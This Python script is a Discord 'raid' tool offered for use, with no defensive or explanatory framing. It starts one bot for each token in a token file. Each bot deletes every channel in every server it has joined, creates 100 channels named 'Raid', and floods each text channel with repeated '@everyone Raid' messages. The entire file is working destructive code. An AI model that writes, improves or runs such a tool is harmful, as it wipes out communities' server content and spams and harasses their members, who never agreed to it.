import sys
import asyncio

try:
    import discord
    from discord.ext import commands
except ImportError:
    print("Load to dependency failed")
    sys.exit(1)

TokenFile = "Tokens"
ChannelNameMessage = "Raid"
ChannelCreateCount = 100
MessageContent = "@everyone Raid"
MessageCount = 10

def LoadTokens():
    try:
        with open(TokenFile, "r", encoding="utf-8") as f:
            return [
                line.strip()
                for line in f
                if line.strip() and not line.strip().startswith("#")
            ]
    except FileNotFoundError:
        print("Tokens is not exist")
        return []

def CreateBot():
    return commands.Bot(
        command_prefix="!",
        intents=discord.Intents.default()
    )

async def RunBot(Bot, Token):
    try:
        @Bot.event
        async def on_ready():
            for Guild in Bot.guilds:
                DeleteTasks = [Channel.delete() for Channel in Guild.channels]
                DeleteResults = await asyncio.gather(*DeleteTasks, return_exceptions=True)
            for Guild in Bot.guilds:
                ChannelTasks = [Guild.create_text_channel(f"{ChannelNameMessage} {Index + 1}") for Index in range(ChannelCreateCount)]
                ChannelResults = await asyncio.gather(*ChannelTasks, return_exceptions=True)
            await asyncio.sleep(5)
            MessageTasks = []
            for Guild in Bot.guilds:
                for Channel in Guild.text_channels: MessageTasks.extend([Channel.send(MessageContent) for Index in range(MessageCount)])
            MessageResults = await asyncio.gather(*MessageTasks, return_exceptions=True)
        await Bot.start(Token)
    except discord.LoginFailure:
        print("Invalid token")
    except Exception as e:
        print(f"Bot error: {e}")
    finally:
        if not Bot.is_closed():
            await Bot.close()

async def MainFunction():
    Tokens = LoadTokens()
    if not Tokens:
        print("Cannot find tokens")
        return

    print(f"{len(Tokens)} bots ready")

    try:
        await asyncio.to_thread(input, "Press Enter to start bots...")
    except KeyboardInterrupt:
        return

    print("Starting bots...")

    Bots = [CreateBot() for Index in Tokens]
    Tasks = [
        asyncio.create_task(RunBot(Bot, Token))
        for Bot, Token in zip(Bots, Tokens)
    ]

    print("All bot startup tasks created.")
    try:
        await asyncio.gather(*Tasks, return_exceptions=True)
    except KeyboardInterrupt:
        pass
    finally:
        for Bot in Bots:
            if not Bot.is_closed():
                await Bot.close()

if __name__ == "__main__":
    try:
        asyncio.run(MainFunction())
    except KeyboardInterrupt:
        print("Program terminated by user")